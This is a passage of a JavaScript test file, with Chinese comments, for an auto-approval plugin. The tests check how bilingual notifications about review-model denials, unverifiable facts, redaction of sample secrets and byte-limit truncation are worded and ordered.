    // 取自原稿第 4 句开头（「适用策略：」/「Applicable policy: 」）：未经确定的策略句不得出现。
    const policyWord = policyPrefix.split('{policy}')[0].trim();
    assert.ok(policyWord.length > 0, '策略句应有固定前缀');
    assert.ok(policyPrefix.startsWith(policyWord), '策略句前缀取自原稿');
    // 原稿第 721 行首句（「审查模型拒绝了 {action}。」/「The review model denied {action}.」）：禁止类同样使用。
    const action = language === 'zh' ? 'pwsh（请求 workspace-write）' : 'pwsh (requested workspace-write)';
    const deniedHead = /** @type {string} */ (linesOf(deniedRow, language, 0)).replace('{action}', action);
    // 原稿等级句（「风险等级：{risk}。」/「Risk level: {risk}.」）：只有实报等级时给；缺等级写 §6.4.7 第 757 行缺失句。
    const levelLine = /** @type {string} */ (linesOf(deniedRow, language, 2));
    assert.ok(levelLine.includes('{risk}') && levelLine.includes('风险等级：') === (language === 'zh'), '等级句模板取自原稿');
    for (const item of cases) {
      const text = composeNotification({ kind: 'model-deny', language, binding: BINDING, conclusion: item.conclusion });
      assert.ok(!text.includes(policyWord), `${language}/${item.label}: 不写未经确定的策略句`);
      assert.ok(!text.includes(SAFETY_CONDITION_ZH) && !text.includes(SAFETY_CONDITION_EN), `${language}/${item.label}: 非安全拒绝不附适用条件`);
      assert.ok(!text.includes(SAFETY_CONSTRAINT_ZH), `${language}/${item.label}: 非安全拒绝不附中文安全说明`);
      assert.ok(!text.includes(SAFETY_CONSTRAINT_EN), `${language}/${item.label}: 非安全拒绝不附英文安全原句`);
      assert.ok(text.includes(`${head}${deniedHead}`), `${language}/${item.label}: 首句用原稿模型拒绝句，不用审批卡的中立拒绝句`);
      assert.doesNotMatch(text, /模型未允许这项操作|The model did not approve this action/u, `${language}/${item.label}: 不复用审批卡句`);
      if (text.includes('用户已禁止或撤销') || text.includes('The user prohibited or withdrew permission for')) {
        assert.fail(`${language}/${item.label}: 旧禁止范围字段不生成禁止句`);
      }
      if (item.conclusion.risk !== undefined) {
        assert.ok(text.includes(`${head}${levelLine.replace('{risk}', RISK_WORD[language][item.conclusion.risk])}`), `${language}/${item.label}: 等级句逐字取自原稿`);
      } else {
        assert.ok(text.includes(`${head}${RISK_MISSING[language]}`), `${language}/${item.label}: 缺等级时写原稿第 757 行缺失句`);
        assert.ok(!text.includes(head + levelLine.split('{risk}')[0]), `${language}/${item.label}: 不把缺等级塞进等级句`);
      }
      // 没有理由时只说明没有理由，不编造原因。
      if (item.label === '没有理由') {
        assert.ok(text.includes(language === 'zh' ? '模型未提供判断理由。' : 'The model did not report a rationale.'), `${language}/${item.label}: 按原稿第 722 行说明未提供理由`);
      }
      if (item.conclusion.missingScope !== undefined) {
        assert.ok(!text.includes(item.conclusion.missingScope), `${language}/${item.label}: 旧 missingScope 不显示`);
      }
      if (item.conclusion.prohibitedScope !== undefined) {
        assert.ok(!text.includes('用户已禁止或撤销') && !text.includes('The user prohibited or withdrew permission for'), `${language}/${item.label}: 旧 prohibitedScope 不选禁止范围句`);
      }
      if (item.conclusion.unverifiedFact !== undefined) {
        assert.ok(!text.includes(item.conclusion.unverifiedFact), `${language}/${item.label}: 旧 unverifiedFact 不显示`);
      }
    }
  }
});

// ── 需求 §4.3／§9.2：决定性来源不可核时说明缺的是哪一类事实，确有未查范围才给续核位置 ─────────

/** 根会话观察失败时审查端口给出的缺项：事件读取失败、投影缺失与待处理输入不可读各一项。 */
const ROOT_UNREADABLE = Object.freeze([
  { role: 'session-material', kind: 'source-unreadable', sessionId: 'root', sourceRole: 'root', detail: 'session root unreadable' },
  { role: 'pending-input', kind: 'projection-missing', sessionId: 'root', sourceRole: 'root' },
  { role: 'pending-input', kind: 'pending-input-unreadable', sessionId: 'root', sourceRole: 'root' },
]);
const PARENT_GAP = Object.freeze([{ sessionId: 'parent', sourceRole: 'parent', fromSeq: 12, toSeq: 40 }]);

test('需求 §4.3：结构化缺项进通知——来源不可读时写具体缺项与来源类别、不退回通用句；没有未查范围不输出继续句；英文通知不含中文类别名', () => {
  // ① 来源不可读：缺的是根会话新增的会话材料与已接收但尚未处理的输入（同一来源的两条待处理输入成因文本相同只写一次）。
  const zh = composeNotification({ kind: 'failure', language: 'zh', binding: BINDING, failureCategory: 'review-failed', failureCode: 'recheck-incomplete', unverifiedFact: ROOT_UNREADABLE, limit: null });
  assert.match(zh, /^\[自动审批\] 无法核实根会话 root 在审查材料固定后新增的会话材料、根会话 root 已接收但尚未处理的输入，本次未自动允许。/u);
  assert.doesNotMatch(zh, /本次操作所需的事实/u, '有结构化缺项时不用通用备用句');
  assert.doesNotMatch(zh, /继续核对/u, '③ 没有未查范围就不说可从哪继续');
  assert.doesNotMatch(zh, /故障消除后可重新申请/u, '缺资料不冒充可恢复故障');
  // ⑤ 英文按同一结构取英文词，不夹中文类别名。
  const en = composeNotification({ kind: 'failure', language: 'en', binding: BINDING, failureCategory: 'review-failed', failureCode: 'recheck-incomplete', unverifiedFact: ROOT_UNREADABLE, limit: null });
  assert.match(en, /^\[auto-approve\] New session material in the root session root since the review material was captured and accepted input awaiting processing in the root session root could not be verified\. This request was not automatically approved\./u);
  assert.doesNotMatch(en, CJK, '英文通知不含中文类别名');
  assert.doesNotMatch(en, /continue checking/u);
  // 类别认不出时如实按 other 写整份复核材料，不猜类别；来源角色认不出只写「会话」。
  const unknown = composeNotification({ kind: 'failure', language: 'en', binding: BINDING, failureCategory: 'review-failed', failureCode: 'recheck-incomplete', unverifiedFact: [{ role: 'nonsense', kind: 'x', sessionId: 's9' }], limit: null });
  assert.match(unknown, /The review material needed to recheck this decision could not be verified\./u);
  const noRole = composeNotification({ kind: 'failure', language: 'zh', binding: BINDING, failureCategory: 'review-failed', failureCode: 'recheck-incomplete', unverifiedFact: [{ role: 'session-material', kind: 'source-unreadable', sessionId: 's9' }], limit: null });
  assert.match(noRole, /无法核实会话 s9 在审查材料固定后新增的会话材料，本次未自动允许。/u);
  // 没有结构化缺项（旧端口或其他原因）：仍是通用备用句，向后兼容。
  const generic = composeNotification({ kind: 'failure', language: 'en', binding: BINDING, failureCategory: 'review-failed', failureCode: 'recheck-failed', limit: null });
  assert.match(generic, /A fact needed for this action could not be verified\. This request was not automatically approved\./u);
  assert.doesNotMatch(generic, /continue checking/u);
});

test('需求 §4.3：确有未查范围时输出「可从…继续核对」，位置点名会话与事件序号；多条位置并列', () => {
  // ② 仍有可用重读位置：续核位置是复核确实没扫完的「会话 × 事件序号」范围。
  const zh = composeNotification({ kind: 'failure', language: 'zh', binding: BINDING, failureCategory: 'review-failed', failureCode: 'recheck-incomplete', unverifiedFact: ROOT_UNREADABLE, continueFrom: PARENT_GAP, limit: null });
  assert.match(zh, /可从父会话 parent 事件序号 12 起继续核对。/u);
  const en = composeNotification({ kind: 'failure', language: 'en', binding: BINDING, failureCategory: 'review-failed', failureCode: 'recheck-incomplete', unverifiedFact: ROOT_UNREADABLE, continueFrom: PARENT_GAP, limit: null });
  assert.match(en, /You can continue checking the parent session parent from event number 12\./u);
  assert.doesNotMatch(en, CJK);
  const two = composeNotification({ kind: 'failure', language: 'en', binding: BINDING, failureCategory: 'review-failed', failureCode: 'recheck-incomplete', unverifiedFact: ROOT_UNREADABLE, continueFrom: [...PARENT_GAP, { sessionId: 's1', sourceRole: 'current', fromSeq: 3, toSeq: 9 }], limit: null });
  assert.match(two, /You can continue checking the parent session parent from event number 12 and the current session s1 from event number 3\./u);
  // 位置缺事件序号或会话标识就不是有界位置：不输出继续句，不编造。
  const bogus = composeNotification({ kind: 'failure', language: 'en', binding: BINDING, failureCategory: 'review-failed', failureCode: 'recheck-incomplete', unverifiedFact: ROOT_UNREADABLE, continueFrom: [{ sessionId: 'parent' }, { fromSeq: 1 }], limit: null });
  assert.doesNotMatch(bogus, /continue checking/u);
});

test('需求 §4.3：运行时把审查端口的结构化缺项与续核位置交给通知；缺项说明随原因文本进记录理由，其他结论的记录不带它', async (t) => {
  const unverifiedFact = [{ role: 'pending-input', kind: 'projection-missing', sessionId: 'root', sourceRole: 'root' }];
  const continueFrom = [...PARENT_GAP];
  // 审查端口（lib/core/reviewer.js）的真实结论形状：原因文本已按审查语言写明缺项与续核位置，结构化字段另给通知。
  const reason = reviewFailureText('en', 'recheck-incomplete', recheckGapDetail('en', { unverifiedFact, continueFrom }));
  const gap = harness({ records: true, review: async () => ({ kind: 'failure', failureCode: 'recheck-incomplete', failureCategory: 'review-failed', reason, unverifiedFact, continueFrom }) });
  t.after(async () => { await gap.runtime.stop(); gap.cleanup(); });
  assert.equal(await gap.request('s1', 'c-gap'), 'rejected');
  await gap.runtime.idle();
  assert.match(gap.sent[0].text, /Accepted input awaiting processing in the root session root could not be verified\. This request was not automatically approved\./u);
  assert.match(gap.sent[0].text, /You can continue checking the parent session parent from event number 12\./u);
  assert.doesNotMatch(gap.sent[0].text, /A fact needed for this action/u, '运行时不再把结构化缺项丢成通用句');
  const row = (await gap.runtime.traceRecords('s1')).records[0];
  const detail = await gap.runtime.traceRecord('s1', row.approvalId);
  assert.equal(row.failureCategory, 'review-failed');
  assert.equal(detail.record.failureCode, 'recheck-incomplete');
  // 记录理由是 gate 的外框加端口原因：缺项与续核位置随端口原因进入，不另加记录字段（白名单之外落不了盘）。
  assert.equal(detail.record.rationale, `Automatic review failed (${reason}); rejected.`, '缺项说明随原因文本进入记录理由');
  assert.match(detail.record.rationale, /unverified: accepted input awaiting processing in the root session root; continue from: the parent session parent from event number 12\)\); rejected\.$/u);

  // 对照：没有缺项的结论，记录理由与通知都不带缺项说明。
  const plain = harness({ records: true, review: async (binding, ctx) => { ctx.onStage('reviewing'); return { kind: 'failure', failureCode: 'model-call-failed', failureCategory: 'review-failed', reason: 'The model call failed.' }; } });
  t.after(async () => { await plain.runtime.stop(); plain.cleanup(); });
  assert.equal(await plain.request('s1', 'c-plain'), 'rejected');
  await plain.runtime.idle();
  const plainRow = (await plain.runtime.traceRecords('s1')).records[0];
  const plainDetail = await plain.runtime.traceRecord('s1', plainRow.approvalId);
  assert.equal(plainDetail.record.rationale, 'Automatic review failed (The model call failed.); rejected.');
  assert.doesNotMatch(plainDetail.record.rationale, /unverified:/u);
  assert.match(plain.sent[0].text, /Model review could not finish: The model call failed\./u);
});

// ── ISS-513：语言时点与插件自产原因的两语句 ─────────────────────────────────────

test('ISS-513：通知语言取规格里请求进入时的快照——申请期间 settings 的语言改了，本条通知仍用进入时语言；规格不带语言才回退 settings', async () => {
  const sent = [];
  const deliver = async (agent, text) => sent.push(text);
  let live = 'zh';
  const notifier = createNotifier({ settings: () => ({ inject: 'all', language: live, injectMaxBytes: 0 }), deliver });
  const base = { binding: { toolName: 'pwsh', target: 'workspace-write' }, agent: { id: 'ag' }, stage: 'reviewing', failureCategory: 'review-failed', failureCode: 'model-call-failed', limit: null };
  // 请求进入时 zh → 申请期间全局语言改成 en → 结算通知仍是进入时的中文（需求 §6.4.6「使用请求进入时的 language.agent」）。
  live = 'en';
  await notifier.notify({ ...base, kind: 'failure', language: 'zh' });
  assert.match(sent[0], /^\[自动审批\] 模型审查未能完成：模型调用失败。本次申请已结束。/u, '通知用进入时的中文');
  // 反向：进入时 en，期间改成 zh，仍是英文。
  live = 'zh';
  await notifier.notify({ ...base, kind: 'failure', language: 'en' });
  assert.match(sent[1], /^\[auto-approve\] Model review could not finish: The model call failed\. This request has ended\./u, '通知用进入时的英文');
  // 规格不带语言（没有请求上下文的调用方）才用 settings 的实时语言。
  await notifier.notify({ kind: 'human-pending', binding: base.binding, agent: base.agent, stage: 'waiting-human' });
  assert.match(sent[2], /^\[自动审批\] pwsh（请求 workspace-write） 已转交人工决定。如已收到这次申请的最终结果，请以该结果为准。/u, '无快照时回退实时语言');
  // 脱敏失败的降级文本同样用进入时快照，不换语。
  const failing = createNotifier({ settings: () => ({ inject: 'all', language: 'en', injectMaxBytes: 0, redactPatterns: ['x'] }), deliver, redact: () => { throw new Error('down'); } });
  const result = await failing.notify({ ...base, kind: 'failure', language: 'zh', decision: { reason: 'boom' } });
  assert.equal(result.result, 'redact-failed-partial');
  assert.match(sent[3], /^\[自动审批\] 模型审查未能完成：模型调用失败。本次申请已结束。/u, '降级文本也用进入时语言');
});

test('ISS-513：没有失败码的插件自产故障按类别选两语句，记录里的 reason 原文不回显进通知；类别表覆盖全部失败类别', () => {
  // 记录用 reason 是 gate 拼好的外框加端口原因；旧实现把它原样回显，英文通知里就出现中文串。
  const mixed = 'Automatic review failed (装配失败：session file missing); rejected.';
  const en = composeNotification({ kind: 'failure', language: 'en', binding: BINDING, stage: 'assembling', failureCategory: 'assemble-failed', decision: { reason: mixed }, limit: null });
  assert.equal(en, '[auto-approve] Preparing material could not finish: Material preparation failed. This request has ended.\nYou can submit a new request after the failure is resolved.', '按类别选英文句');
  assert.doesNotMatch(en, CJK, '英文通知不含中文原因串');
  const internal = composeNotification({ kind: 'failure', language: 'en', binding: BINDING, stage: 'error', failureCategory: 'internal-error', decision: { reason: '审批内部错误：boom' }, limit: null });
  assert.match(internal, /^\[auto-approve\] Error could not finish: Internal plugin error\. This request has ended\./u);
  assert.doesNotMatch(internal, CJK);
  const zh = composeNotification({ kind: 'failure', language: 'zh', binding: BINDING, stage: 'assembling', failureCategory: 'assemble-failed', decision: { reason: 'Automatic review failed (Material assembly failed: boom); rejected.' }, limit: null });
  assert.match(zh, /^\[自动审批\] 准备材料未能完成：材料准备失败。本次申请已结束。/u, '中文通知按类别选中文句');
  assert.doesNotMatch(zh, /Automatic review failed/u, '中文通知不回显英文原文');
  // 有失败码时失败码句优先（需求 §6.4.6 的具体句）；review-failed 没有类别句，交由审查端口自带的两语失败码句。
  assert.ok(!NOTIFY_FAILURE_CATEGORIES.includes('review-failed'), 'review-failed 不设类别句');
  assert.deepEqual(
    [...NOTIFY_FAILURE_CATEGORIES, 'review-failed', 'plugin-stopped', 'unknown'].sort(),
    [...FAILURE_CATEGORIES].sort(),
    '类别表与失败类别闭集对账：除 review-failed／plugin-stopped／unknown 外全覆盖',
  );
  for (const category of NOTIFY_FAILURE_CATEGORIES) {
    const enText = composeNotification({ kind: 'failure', language: 'en', binding: BINDING, stage: 'reviewing', failureCategory: category, decision: { reason: '审批内部错误' }, limit: null });
    assert.doesNotMatch(enText, CJK, `${category}: 英文通知不含中文`);
  }
});

test('通知摘录先处理再裁剪：跨越摘录边界的敏感值不残留原文前缀（ISS-668）', async () => {
  const sent = [];
  const deliver = async (agent, text) => sent.push(text);
  const seenCalls = [];
  // 出口规则按配置的正则处理；同时记录每次处理的输入，确认摘录输入在裁剪前已处理。
  const redact = (text, patterns) => {
    seenCalls.push(text);
    let out = text;
    for (const pattern of patterns) out = out.replace(new RegExp(pattern, 'gu'), '[redacted]');
    return out;
  };
  const notifier = createNotifier({
    settings: () => ({ inject: 'all', language: 'zh', injectMaxBytes: 0, redactPatterns: ['password=s3cretpw'] }),
    deliver,
    redact,
  });
  const binding = { toolName: 'pwsh', target: 'workspace-write', arguments: { command: 'x' } };
  // 理由与范围的起点落在 DETAIL_CLAIM_BYTES（600）之前 10 个字符处：先按摘录上限截短再处理会留下
  // "password=s" 一类前缀，先处理再裁剪则整段替换为固定占位。
  const secret = 'password=s3cretpw';
  const rationale = `${'A'.repeat(590)}${secret}`;
  const scope = `${'B'.repeat(590)}${secret}`;
  await notifier.notify({
    kind: 'model-deny',
    language: 'zh',
    agent: { id: 'ag' },
    binding,
    cause: 'unclassified',
    conclusion: { risk: 'low', rationale },
    decision: { kind: 'model-deny', reason: '越权' },
    stage: 'reviewing',
  });
  const text = sent.at(-1);
  assert.doesNotMatch(text, /passwor|s3cret|3cretpw/u, `通知残留原文前缀：${text}`);
  assert.match(text, /\[redacted\]/u, '敏感值整段替换后才进入长度截断');
  // 安全分类下的理由摘录走同一路径：同样先处理再按摘录上限裁剪，不能残留原文前缀。
  await notifier.notify({
    kind: 'model-deny',
    language: 'zh',
    agent: { id: 'ag' },
    binding,
    conclusion: { denialKind: 'unsafe', risk: 'low', rationale: scope },
    decision: { kind: 'model-deny', reason: '越权' },
    stage: 'reviewing',
  });
  assert.doesNotMatch(sent.at(-1), /passwor|s3cret/u, `安全分类理由摘录残留原文前缀：${sent.at(-1)}`);
  assert.match(sent.at(-1), /\[redacted\]/u, '安全分类理由摘录同样先处理再裁剪');
  // 通知末尾的命令摘录同样先处理再按 COMMAND_CLAIM_BYTES（240）裁剪。
  await notifier.notify({
    kind: 'allowed',
    language: 'zh',
    agent: { id: 'ag' },
    binding: { ...binding, arguments: { command: `${'C'.repeat(230)}${secret}` } },
    decision: { kind: 'model-allow', reason: '' },
    stage: 'reviewing',
  });
  assert.doesNotMatch(sent.at(-1), /passwor|s3cret/u, `命令摘录残留原文前缀：${sent.at(-1)}`);
  assert.match(sent.at(-1), /\[redacted\]/u, '命令摘录同样先处理再裁剪');
  assert.ok(seenCalls.some((input) => input.includes(secret)), '摘录输入必须在自身长度裁剪之前交给出口规则');
  // 处理失败仍走降级正文：不带理由与范围，也不带原文。
  const failing = createNotifier({
    settings: () => ({ inject: 'all', language: 'zh', injectMaxBytes: 0, redactPatterns: ['x'] }),
    deliver,
    redact: () => { throw new Error('down'); },
  });
  const result = await failing.notify({
    kind: 'model-deny',
    language: 'zh',
    agent: { id: 'ag' },
    binding,
    conclusion: { risk: 'high', rationale: `${'A'.repeat(595)}${secret}` },
    decision: { kind: 'model-deny', reason: '越权' },
    stage: 'reviewing',
  });
  assert.equal(result.result, 'redact-failed-partial');
  assert.doesNotMatch(sent.at(-1), /passwor|s3cret/u, '处理失败的降级正文不带原文');
});

test('ISS-657：没有理由、只能传达部分理由与无法传达已有理由分别说明', async () => {
  const zhMissing = composeNotification({ kind: 'model-deny', language: 'zh', binding: BINDING, conclusion: { risk: 'high' } });
  assert.match(zhMissing, /模型未提供判断理由。/u, '没有理由时如实说未提供');
  assert.doesNotMatch(zhMissing, /部分理由|未能提供/u, '不把未提供说成省略');
  const zhPartial = composeNotification({ kind: 'model-deny', language: 'zh', binding: BINDING, conclusion: { risk: 'high', rationale: `${'长'.repeat(600)}尾` } });
  assert.match(zhPartial, /本通知只包含部分理由。/u, '超过单项摘录上限时说明只包含部分');
  const enPartial = composeNotification({ kind: 'model-deny', language: 'en', binding: BINDING, conclusion: { risk: 'high', rationale: `${'x'.repeat(600)}tail` } });
  assert.match(enPartial, /this notice includes only part of the rationale/iu);
  // 处理失败：已有理由但通知无法传达，如实说明而不是表现成“没有理由”。
  const sent = [];
  const failing = createNotifier({
    settings: () => ({ inject: 'all', language: 'zh', injectMaxBytes: 0, redactPatterns: ['x'] }),
    deliver: (agent, text) => sent.push(text),
    redact: () => { throw new Error('down'); },
  });
  const result = await failing.notify({
    kind: 'model-deny',
    language: 'zh',
    agent: { id: 'ag' },
    binding: BINDING,
    conclusion: { denialKind: 'unsafe', risk: 'high', rationale: '会删除不可恢复的数据' },
    decision: { kind: 'model-deny', reason: '越权' },
    stage: 'reviewing',
  });
  assert.equal(result.result, 'redact-failed-partial');
  assert.match(sent.at(-1), /本通知未能提供模型给出的理由。/u, '无法传达时说明这一状态');
  assert.doesNotMatch(sent.at(-1), /会删除不可恢复的数据/u, '降级正文不带原文');
  assert.doesNotMatch(sent.at(-1), /模型未提供判断理由/u, '不把无法传达说成模型未提供');
  // 脱敏失败降级：实报等级仍在；unsafe 分类附安全约束；缺正文且未报等级时不写缺等级句。
  assert.match(sent.at(-1), /风险等级：高。/u, '降级保留实报等级');
  assert.match(sent.at(-1), literal(SAFETY_CONDITION_ZH), 'unsafe 分类降级附适用条件');
  assert.match(sent.at(-1), literal(SAFETY_CONSTRAINT_ZH), 'unsafe 分类降级附中文安全说明');
  assert.doesNotMatch(sent.at(-1), /模型未提供风险等级/u, '降级不追加缺等级句');
  await failing.notify({
    kind: 'model-deny',
    language: 'zh',
    agent: { id: 'ag' },
    binding: BINDING,
    conclusion: { rationale: '有理由但无等级' },
    stage: 'reviewing',
  });
  assert.doesNotMatch(sent.at(-1), /模型未提供风险等级/u, '缺等级降级不写缺失句');
  assert.doesNotMatch(sent.at(-1), /风险等级：/u, '缺等级降级不编造等级句');
  await failing.notify({
    kind: 'model-deny',
    language: 'zh',
    agent: { id: 'ag' },
    binding: BINDING,
    conclusion: { denialKind: 'unsafe', risk: 'critical', rationale: '会删除不可恢复的数据', policyLoaded: false },
    stage: 'reviewing',
  });
  assert.match(sent.at(-1), /风险等级：严重。/u, '危险分类降级保留实报等级');
  assert.match(sent.at(-1), literal(SAFETY_CONDITION_ZH), '危险分类降级附适用条件');
  assert.match(sent.at(-1), literal(SAFETY_CONSTRAINT_ZH), '危险分类降级附中文安全说明');
  assert.equal(sent.at(-1).split(SAFETY_CONSTRAINT_EN).length - 1, 1, '危险分类降级附指定英文原句一次');
  assert.match(sent.at(-1), /随包策略不可用/u, '降级保留策略不可用句');
  assert.doesNotMatch(sent.at(-1), /会删除不可恢复的数据/u, '降级正文不带原文');
  // 原因不明且处理失败：降级句只陈述拒绝，不能同时出现「没有说明原因」与「未能提供理由」。
  await failing.notify({
    kind: 'model-deny',
    language: 'zh',
    agent: { id: 'ag' },
    binding: BINDING,
    cause: 'unclassified',
    conclusion: { risk: 'low', rationale: '模型给过理由' },
    decision: { kind: 'model-deny', reason: '越权' },
    stage: 'reviewing',
  });
  assert.match(sent.at(-1), /本通知未能提供模型给出的理由。/u);
  assert.doesNotMatch(sent.at(-1), /没有说明原因/u, '无法传达不能同时说成没有原因');
  assert.doesNotMatch(sent.at(-1), /模型未提供判断理由/u);
  // 处理失败降级时保留熔断恢复条件句，不带正文。
  const suspended = composeNotification({
    kind: 'failure', language: 'zh', binding: BINDING, failureCategory: 'review-failed',
    redactionFailed: true,
    routeSuspended: { model: 'deepseek/flash', count: 2, threshold: 2, fallback: true, actual: 'deepseek/pro', source: '全局默认' },
  });
  assert.match(suspended, /已暂停向它发起审查；本次改用 deepseek\/pro（全局默认）/u);
});

test('通知按字节上限截断时先保拒绝句与英文安全原句，再保理由与等级，固定行与命令依次让位', async () => {
  const long = '安'.repeat(400);
  const risk = composeNotification({
    kind: 'model-deny', language: 'zh', binding: BINDING,
    conclusion: { risk: 'critical', denialKind: 'unsafe', rationale: long, policyLoaded: true },
  });
  assert.ok(Buffer.byteLength(risk, 'utf8') > 600);
  const clipped = clipBytes(risk, 600);
  // 直接按字节截断会切掉末尾安全说明；通知层必须先保住固定尾句再裁剪正文。
  assert.ok(!clipped.includes(SAFETY_CONSTRAINT_EN), '对照：直接截断确实会丢掉英文安全说明');
  const headOf = (language) => `${language === 'zh' ? HEAD_ZH : HEAD_EN}${copyLine('6.4.6', '模型拒绝／模型给出的理由', language, 0)
    .replace('{action}', language === 'zh' ? 'pwsh（请求 workspace-write）' : 'pwsh (requested workspace-write)')}`;
  const reasonOf = (language) => `${language === 'zh' ? HEAD_ZH : HEAD_EN}${copyLine('6.4.6', '模型拒绝／模型给出的理由', language, 1)
    .replace('{reason}', language === 'zh' ? '删除了唯一的备份' : 'deletes the only backup')}`;
  const levelOf = (language) => `${language === 'zh' ? HEAD_ZH : HEAD_EN}${copyLine('6.4.6', '模型拒绝／模型给出的理由', language, 2)
    .replace('{risk}', RISK_WORD[language].critical)}`;
  const longBinding = { toolName: 'pwsh', target: 'workspace-write', arguments: { command: `icacls D:\\Q\\proj /grant Users:R ${'x'.repeat(300)}` } };
  const send = async (language, max) => {
    const out = [];
    await createNotifier({
      settings: () => ({ inject: 'all', language, injectMaxBytes: max, redactPatterns: [] }),
      deliver: (agent, text) => out.push(text),
    }).notify({ kind: 'model-deny', language, agent: { id: 'ag' }, binding: longBinding, conclusion: { risk: 'critical', denialKind: 'unsafe', rationale: language === 'zh' ? '删除了唯一的备份' : 'deletes the only backup', policyLoaded: true } });
    return out[0];
  };
  const conditionLine = (language) => `${language === 'zh' ? HEAD_ZH : HEAD_EN}${conditionOf(language)}`;
  const constraintLine = () => `${HEAD_ZH}${constraintZhOf()}`;
  const sendLong = async (max) => {
    const out = [];
    await createNotifier({
      settings: () => ({ inject: 'all', language: 'zh', injectMaxBytes: max, redactPatterns: [] }),
      deliver: (agent, text) => out.push(text),
    }).notify({ kind: 'model-deny', language: 'zh', agent: { id: 'ag' }, binding: BINDING, conclusion: { risk: 'critical', denialKind: 'unsafe', rationale: long, policyLoaded: true } });
    return out[0];
  };
  // 600/760：长理由放不下整行，但关键理由的前缀先于固定行出现；等级也先于固定行保留。
  const at600 = await sendLong(600);
  const rows600 = at600.split('\n');
  assert.ok(Buffer.byteLength(at600, 'utf8') <= 600, '结果不超上限');
  assert.equal(rows600[0], headOf('zh'), '600 字节：拒绝句整行保留');
  assert.ok(at600.includes(SAFETY_CONSTRAINT_EN), '600 字节：指定英文安全原句整句可见');
  assert.equal(at600.split(SAFETY_CONSTRAINT_EN).length - 1, 1, '600 字节：英文原句只一次');
  assert.equal(SAFETY_CONSTRAINT_EN, constraintEnOf(), '整句即 §6.4.6 第 727 行英文列');
  assert.equal(SAFETY_CONSTRAINT_ZH, constraintZhOf());
  assert.ok(rows600.includes(levelOf('zh')), '600 字节：等级整行先于固定行保留');
  const reason600 = rows600.find((row) => row.startsWith(`${HEAD_ZH}审查模型的理由：`));
  assert.ok(reason600 !== undefined, '600 字节：理由前缀保留');
  assert.match(reason600, /本通知只包含部分理由。/u, '600 字节：部分理由如实声明');
  assert.doesNotMatch(at600, /用户同意只改变授权范围|不得用变通办法/u, '600 字节：固定行让位给理由，不出现残句');
  assert.ok(!rows600.includes('…'), '600 字节：理由行已带省略号，不再另加省略行');
  // 760 字节：理由前缀随预算增长，等级仍在，固定行继续让位。
  const at760 = await sendLong(760);
  const rows760 = at760.split('\n');
  assert.ok(Buffer.byteLength(at760, 'utf8') <= 760);
  assert.equal(rows760[0], headOf('zh'), '760 字节：拒绝句整行保留');
  assert.equal(at760.split(SAFETY_CONSTRAINT_EN).length - 1, 1, '760 字节：英文原句只一次');
  assert.ok(rows760.includes(levelOf('zh')), '760 字节：等级整行保留');
  const reason760 = rows760.find((row) => row.startsWith(`${HEAD_ZH}审查模型的理由：`));
  assert.ok(reason760 !== undefined, '760 字节：理由前缀保留');
  assert.ok(Buffer.byteLength(reason760, 'utf8') > Buffer.byteLength(reason600, 'utf8'), '760 字节：理由前缀随预算增加');
  assert.doesNotMatch(at760, /用户同意只改变授权范围|不得用变通办法/u, '760 字节：固定行继续让位给理由');
  assert.ok(!rows760.includes('…'), '760 字节：不追加第二个省略号');
  // 能放下全部：理由、等级、固定行与命令摘录都按原行出现。
  for (const [language, max] of [['zh', 1300], ['en', 1000]]) {
    const text = await send(language, max);
    const rows = text.split('\n');
    assert.ok(Buffer.byteLength(text, 'utf8') <= max, `${language}/${max}: 不超上限`);
    assert.equal(rows[0], headOf(language), `${language}/${max}: 拒绝句整行保留`);
    assert.equal(text.split(SAFETY_CONSTRAINT_EN).length - 1, 1, `${language}/${max}: 英文原句整句且只一次`);
    assert.ok(rows.includes(reasonOf(language)), `${language}/${max}: 理由整行保留`);
    assert.ok(rows.includes(levelOf(language)), `${language}/${max}: 等级整行保留`);
    assert.ok(rows.includes(conditionLine(language)), `${language}/${max}: 适用条件整行保留`);
    if (language === 'zh') assert.ok(rows.includes(constraintLine()), 'zh/1300: 中文安全说明整行保留');
    assert.ok(rows.some((row) => row.startsWith(language === 'zh' ? '命令：' : 'Command: ')), `${language}/${max}: 辅助命令摘录可放时保留`);
    assert.ok(!text.endsWith('\n…'), `${language}/${max}: 全部放下时不标省略`);
  }
  // 关键理由与等级放得下时，固定行只占剩余预算，不得把它们挤掉。
  for (const [language, max] of [['zh', 900], ['en', 660]]) {
    const text = await send(language, max);
    const rows = text.split('\n');
    const conditionPrefix = language === 'zh' ? `${HEAD_ZH}用户同意只改变授权范围` : `${HEAD_EN}User consent changes`;
    const constraintPrefix = language === 'zh' ? `${HEAD_ZH}不得用变通办法` : undefined;
    assert.ok(Buffer.byteLength(text, 'utf8') <= max, `${language}/${max}: 不超上限`);
    assert.equal(rows[0], headOf(language), `${language}/${max}: 拒绝句整行保留`);
    assert.equal(text.split(SAFETY_CONSTRAINT_EN).length - 1, 1, `${language}/${max}: 英文原句整句且只一次`);
    assert.ok(rows.includes(reasonOf(language)), `${language}/${max}: 理由整行未被固定行挤掉`);
    assert.ok(rows.includes(levelOf(language)), `${language}/${max}: 等级整行未被固定行挤掉`);
    const reasonIndex = rows.indexOf(reasonOf(language));
    const conditionIndex = rows.findIndex((row) => row.startsWith(conditionPrefix));
    assert.ok(conditionIndex > reasonIndex, `${language}/${max}: 理由排在适用条件之前`);
    assert.ok(rows.some((row) => row.startsWith(conditionPrefix)), `${language}/${max}: 固定行按剩余预算出现前缀`);
    if (language === 'zh') assert.ok(rows.some((row) => row.startsWith(constraintPrefix)), 'zh/900: 中文安全说明前缀出现');
    assert.ok(!rows.some((row) => row.startsWith(language === 'zh' ? '命令：' : 'Command: ')), `${language}/${max}: 放不下的命令整行让位`);
    assert.ok(!rows.includes('…'), `${language}/${max}: 固定行已是前缀时不另加省略行`);
    assert.ok(rows.some((row) => row.endsWith('…')), `${language}/${max}: 截断在前缀行末可见`);
    const allowed = new Set([headOf(language), reasonOf(language), levelOf(language), SAFETY_CONSTRAINT_EN]);
    assert.ok(rows.every((row) => allowed.has(row)
      || row.startsWith(conditionPrefix)
      || (language === 'zh' && row.startsWith(constraintPrefix))), `${language}/${max}: 省略行只整行让位，不留其他残句`);
  }
  // 理由与等级放得下、固定行放不下：固定行整套让位，理由与等级仍保留。
  for (const [language, max] of [['zh', 500], ['en', 480]]) {
    const text = await send(language, max);
    assert.ok(Buffer.byteLength(text, 'utf8') <= max, `${language}/${max}: 不超上限`);
    assert.deepEqual(text.split('\n'), [headOf(language), reasonOf(language), levelOf(language), SAFETY_CONSTRAINT_EN, '…'],
